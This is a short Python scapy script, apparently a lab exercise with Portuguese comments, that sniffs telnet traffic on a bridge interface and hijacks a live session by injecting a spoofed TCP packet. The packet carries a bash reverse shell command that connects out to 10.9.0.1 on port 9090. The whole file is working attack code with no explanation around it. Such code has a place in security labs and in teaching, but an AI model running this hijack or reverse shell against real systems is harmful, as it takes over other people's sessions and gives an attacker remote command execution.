#!/usr/bin/env python3
from scapy.all import *

enter_count = 0
attacked = False

def spoof_packet(pkt):
    global enter_count, attacked

    if attacked:
        return
    if TCP in pkt and pkt[TCP].payload and pkt[TCP].dport == 23:
        payload = bytes(pkt[TCP].payload)
        if b'\r' in payload:
            enter_count += 1
            if enter_count <= 2:
                return

            # Criar pacote malicioso
            ip = IP(src=pkt[IP].src, dst=pkt[IP].dst)
            tcp = TCP(
                sport=pkt[TCP].sport,
                dport=23,
                flags="PA",
                seq=pkt[TCP].seq + len(payload),
                ack=pkt[TCP].ack
            )
            data = "/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\r\x00"

            spoofed_pkt = ip/tcp/data
            send(spoofed_pkt, verbose=0)
            print("Ataque Reverse Shell injetado!")
            attacked = True
            exit(0)

interface = "br-ca77c0a9c3f2"
sniff(iface=interface, filter="tcp port 23", prn=spoof_packet, store=0)
